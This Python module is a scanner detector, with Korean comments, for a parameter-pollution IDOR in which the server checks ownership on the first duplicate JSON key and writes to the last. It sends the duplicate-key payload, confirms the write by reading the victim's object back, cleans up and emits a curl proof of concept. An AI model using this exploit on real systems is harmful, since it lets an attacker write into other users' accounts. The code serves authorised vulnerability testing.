"""파라미터 오염(HPP) 쓰기 IDOR 탐지기 — '검사는 첫 값, 사용은 끝 값' 우회.

Manipulate Basket 류: 서버가 소유권 검사는 반복 파라미터의 **첫** occurrence 로,
실제 삽입/대상은 **끝** occurrence 로 한다(basketItems.ts: `basketIds[0]` 검사 →
`basketIds[basketIds.length-1]` 삽입). 같은 파라미터를 [내 것, 피해자] 순서로 **중복
전송**하면 검사는 통과(첫=내 것)하고 대상은 피해자(끝)가 된다.

대상 서버가 `req.body` 가 아니라 **rawBody 를 커스텀 파싱(중복 키 보존)** 하므로,
본문은 dict 직렬화(중복 키 소실)가 아니라 '중복 키를 담은 raw JSON 문자열'로 보낸다.

0-FP 확정(측정 3신호가 모두 성립할 때만):
  1. 대조군 : 피해자 값 '단독' 쓰기 → 거부(401/403)      — 소유권 검사가 실재함을 증명
  2. 익스플로잇 : [내것, 피해자] 중복 쓰기 → 수락(2xx)
  3. 리드백 : 피해자 객체 조회에 방금 쓴 레코드(대상값)가 **새로** 나타남(쓰기 전후 차등)
공유서버 예절: 확인 후 추가한 레코드를 삭제(가능 시). 인가된 테스트 대상 전용.
"""

from __future__ import annotations

import json
from dataclasses import dataclass, field

import requests

from ..core.finding import VULN_IDOR, Evidence, Finding
from .base import Detector


def _jsonable(v):
    """순수 숫자 문자열은 int 로(서버 타입 엄격 대응), 아니면 원본."""
    if isinstance(v, str) and v.isdigit():
        return int(v)
    return v


def _count_value(obj, value) -> int:
    """중첩 JSON 안에서 value 와 '값'이 일치하는 리프의 개수(구조 무관 존재/증가 판정용)."""
    sval = str(value)
    if isinstance(obj, dict):
        return sum(_count_value(v, value) for v in obj.values())
    if isinstance(obj, list):
        return sum(_count_value(v, value) for v in obj)
    return 1 if str(obj) == sval else 0


@dataclass
class ParamPollutionIDORTarget:
    """HPP 쓰기 IDOR 검사 대상(두 계정 A=공격자, B=피해자 필요)."""

    write_url: str                       # 쓰기 엔드포인트(POST)
    pollute_param: str                   # 중복 전송할 소유-참조 파라미터(예: "BasketId")
    attacker_value: str                  # A 소유값 — 첫 occurrence(검사 통과용)
    victim_value: str                    # B 소유값 — 끝 occurrence(서버가 실제 사용)
    body_fields: dict = field(default_factory=dict)   # 그 외 필수 본문(ProductId, quantity…)
    attacker_headers: dict = field(default_factory=dict)
    method: str = "POST"
    # --- 리드백(강한 확정): 피해자 객체 조회 ---
    verify_url: str | None = None        # 피해자 객체 조회(GET) 단일(빠른 경로), 예: /rest/basket/<victim>
    verify_urls: list = field(default_factory=list)  # 리드백 후보 전수(id-출현 스윕 — 쌍 미상 시)
    verify_headers: dict = field(default_factory=dict)
    match_value_field: str = "ProductId"  # 리드백에서 '우리 레코드'를 표시하는 본문 필드
    # --- 공유서버 예절: 추가 레코드 정리 ---
    item_id_field: str = "id"            # 익스플로잇 응답에서 생성된 레코드 id 필드
    delete_url_template: str | None = None  # 예: "/api/BasketItems/{id}" (정리용 DELETE)


class ParamPollutionIDORDetector(Detector):
    vuln_type = VULN_IDOR

    def __init__(self, timeout: float = 10.0) -> None:
        self.timeout = timeout

    # 네트워크 경계 — 테스트에서 가짜로 교체(오프라인 결정론 검증)
    def _post_raw(self, url, raw_body, headers):
        r = requests.request("POST", url, data=raw_body,
                             headers={**(headers or {}), "Content-Type": "application/json"},
                             timeout=self.timeout)
        try:
            js = r.json()
        except Exception:  # noqa: BLE001
            js = None
        return r.status_code, js

    def _read(self, url, headers):
        r = requests.get(url, headers=headers or {}, timeout=self.timeout)
        try:
            js = r.json()
        except Exception:  # noqa: BLE001
            js = None
        return r.status_code, js

    def _delete(self, url, headers):
        try:
            return requests.delete(url, headers=headers or {}, timeout=self.timeout).status_code
        except Exception:  # noqa: BLE001
            return 0

    def _raw_body(self, target: ParamPollutionIDORTarget, *, victim_only: bool) -> str:
        """중복 키 raw JSON. victim_only=True 면 피해자 값 '단독'(대조군)."""
        parts: list[str] = []
        if victim_only:
            parts.append(f"{json.dumps(target.pollute_param)}:"
                         f"{json.dumps(_jsonable(target.victim_value))}")
        else:
            parts.append(f"{json.dumps(target.pollute_param)}:"
                         f"{json.dumps(_jsonable(target.attacker_value))}")   # 첫=내것(검사 통과)
        for k, v in target.body_fields.items():
            parts.append(f"{json.dumps(k)}:{json.dumps(v)}")
        if not victim_only:
            parts.append(f"{json.dumps(target.pollute_param)}:"
                         f"{json.dumps(_jsonable(target.victim_value))}")     # 끝=피해자(서버 사용)
        return "{" + ",".join(parts) + "}"

    def _raw_single(self, target: ParamPollutionIDORTarget, owner_value, body_fields: dict) -> str:
        """비오염 단일 owner 값 raw JSON(참조값 검증·복구용) — 공격자 자기 쓰기 유효성 확인."""
        parts = [f"{json.dumps(target.pollute_param)}:{json.dumps(_jsonable(owner_value))}"]
        for k, v in body_fields.items():
            parts.append(f"{json.dumps(k)}:{json.dumps(v)}")
        return "{" + ",".join(parts) + "}"

    def _repair_reference(self, target: ParamPollutionIDORTarget) -> bool:
        """관측 본문의 참조값이 서버오류(5xx)를 내면(예: 삭제된 상품 id) 작동하는 값으로 교체.

        공격자 **자기 owner 값**으로 비오염 쓰기를 시도 → 2xx 면 본문 유효(그대로). 실패면
        match 필드(숫자 외래키)값을 [관측값, 1..5]로 바꿔 자기 쓰기가 2xx 되는 값을 찾는다.
        생성된 항목은 정리. 범용(죽은 참조·잘못된 관측값에 강건, 확정은 자기 쓰기 2xx). 못 찾으면 False."""
        mf = target.match_value_field
        observed = target.body_fields.get(mf)
        tried: list = []
        cands: list = [observed] + [c for c in (1, 2, 3, 4, 5) if c != observed]
        for cand in cands:
            if cand in tried:
                continue
            tried.append(cand)
            bf = dict(target.body_fields)
            if cand is not None:
                bf[mf] = cand
            try:
                st, js = self._post_raw(target.write_url,
                                        self._raw_single(target, target.attacker_value, bf),
                                        target.attacker_headers)
            except Exception:  # noqa: BLE001
                continue
            if st in (200, 201):
                # 정리: 방금 자기 바스켓에 만든 항목 삭제
                cid = None
                if isinstance(js, dict):
                    data = js.get("data") if isinstance(js.get("data"), dict) else js
                    if isinstance(data, dict):
                        cid = data.get(target.item_id_field)
                if cid is not None and target.delete_url_template:
                    self._delete(target.delete_url_template.format(id=cid), target.attacker_headers)
                target.body_fields = bf   # 유효 참조값으로 복구(관측값이면 변화 없음)
                return True
        return False   # 자기 쓰기 자체가 안 됨 → 유효 본문 못 구성

    def run(self, session, target: ParamPollutionIDORTarget) -> list[Finding]:  # type: ignore[override]
        if str(target.attacker_value) == str(target.victim_value):
            return []  # 두 값이 같으면 교차 성립 안 함
        # 참조값 검증·복구: 관측 본문이 자기 쓰기에서 실패하면(죽은 상품 등) 작동 값으로 교체.
        # 복구 불가(자기 쓰기도 안 됨)면 이 타깃으론 확정 불가 → 스킵(과탐 방지).
        if not self._repair_reference(target):
            return []
        match_val = target.body_fields.get(target.match_value_field)

        # 1) 대조군: 피해자 값 '단독' → 소유권 검사가 거부해야 함(검사 실재 증명)
        try:
            ctl_st, _ = self._post_raw(target.write_url,
                                       self._raw_body(target, victim_only=True),
                                       target.attacker_headers)
        except Exception:  # noqa: BLE001
            return []
        if ctl_st not in (401, 403):
            return []  # 거부 안 됨 → 이 '오염 우회'로 특정되는 취약점이 아님(과탐 방지)

        # 리드백 후보: verify_url(빠른 경로) 먼저, 그다음 verify_urls(전수 스윕) — 중복 제거.
        # 쌍을 하드코딩하지 않고 '쓴 대상값이 어느 피해자 조회에 새로 나타나나'로 역추적(범용).
        readback_urls: list[str] = []
        for u in ([target.verify_url] if target.verify_url else []) + list(target.verify_urls or []):
            if u and u not in readback_urls:
                readback_urls.append(u)

        # 2) 리드백 before(각 후보 조회에 우리 대상값이 이미 몇 개 있나)
        before_map: dict[str, int] = {}
        if match_val is not None:
            for u in readback_urls:
                try:
                    _st, bjs = self._read(u, target.verify_headers)
                    if bjs is not None:
                        before_map[u] = _count_value(bjs, match_val)
                except Exception:  # noqa: BLE001
                    pass

        # 3) 익스플로잇: [내것, …, 피해자] 중복 → 수락돼야 함
        try:
            ex_st, ex_js = self._post_raw(target.write_url,
                                          self._raw_body(target, victim_only=False),
                                          target.attacker_headers)
        except Exception:  # noqa: BLE001
            return []
        if ex_st not in (200, 201):
            return []
        added_id = None
        if isinstance(ex_js, dict):
            data = ex_js.get("data") if isinstance(ex_js.get("data"), dict) else ex_js
            if isinstance(data, dict):
                added_id = data.get(target.item_id_field)

        # 4) 리드백 after: 어느 후보 조회든 우리 대상값이 '새로' 나타났는지(차등) → 확정
        confirmed = False
        before = after = None
        if match_val is not None:
            for u in readback_urls:
                b = before_map.get(u)
                if b is None:
                    continue
                try:
                    _st, ajs = self._read(u, target.verify_headers)
                    a_cnt = _count_value(ajs, match_val) if ajs is not None else None
                except Exception:  # noqa: BLE001
                    a_cnt = None
                if a_cnt is not None and a_cnt > b:
                    confirmed = True
                    before, after = b, a_cnt
                    break

        # 5) 공유서버 예절: 추가 레코드 정리(가능 시)
        cleaned = None
        if added_id is not None and target.delete_url_template:
            cleaned = self._delete(
                target.delete_url_template.format(id=added_id), target.attacker_headers) in (200, 204)

        if not confirmed:
            return []  # 리드백 차등 미확인 → 확정 안 함(0-FP)

        return [self._finding(target, match_val, before, after, added_id, cleaned)]

    def _finding(self, target, match_val, before, after, added_id, cleaned):
        pp = target.pollute_param
        auth = ""
        if target.attacker_headers:
            auth = " " + " ".join(
                f'-H "{k}: Bearer <ATTACKER_TOKEN>"' if k.lower() == "authorization"
                else f'-H "{k}: <{k}>"' for k in target.attacker_headers)
        raw = self._raw_body(target, victim_only=False)
        complete_poc = {
            "type": "param-pollution-idor",
            "curl": (f"curl -s -X {target.method}{auth} -H 'Content-Type: application/json' "
                     f"--data-raw '{raw}' \"{target.write_url}\""),
            "note": (f"{pp} 를 [내것={target.attacker_value}, 피해자={target.victim_value}] 로 중복 전송 — "
                     "서버가 소유권은 첫 값으로 검사하고 대상은 끝 값으로 사용해 피해자 객체에 쓰기 성립."),
        }
        return Finding(
            vuln_type=self.vuln_type,
            location={"url": target.write_url, "method": target.method, "param": pp},
            signal="param-pollution-idor",
            confidence=0.92,
            evidence=Evidence(
                request=(f"대조군(피해자 {pp} 단독)=거부 → 익스플로잇([내것,피해자] 중복)=수락 "
                         f"→ 피해자 조회 {target.match_value_field}={match_val} 개수 {before}→{after}"),
                response_excerpt=(f"{pp}: 검사=첫값(내것 {target.attacker_value}), "
                                  f"사용=끝값(피해자 {target.victim_value}); 리드백 차등 +{(after or 0)-(before or 0)}"),
                detail={
                    "param": pp,
                    "attacker_value": target.attacker_value,
                    "victim_value": target.victim_value,
                    "verify_before": before,
                    "verify_after": after,
                    "added_id": added_id,
                    "cleaned_up": cleaned,
                    "complete_poc": complete_poc,
                },
            ),
            repro_steps=[
                f"대조군: {pp}={target.victim_value}(피해자) 단독 쓰기 → 401/403 거부(검사 실재)",
                f"익스플로잇: {pp} 를 [내것, 피해자] 로 중복 전송 → 수락(서버는 끝 값 사용)",
                f"리드백: 피해자 객체 조회에 {target.match_value_field}={match_val} 가 새로 나타남(차등 확인)",
            ],
            preconditions={"accounts": ["A", "B"], "type": "param-pollution", "param": pp},
        )
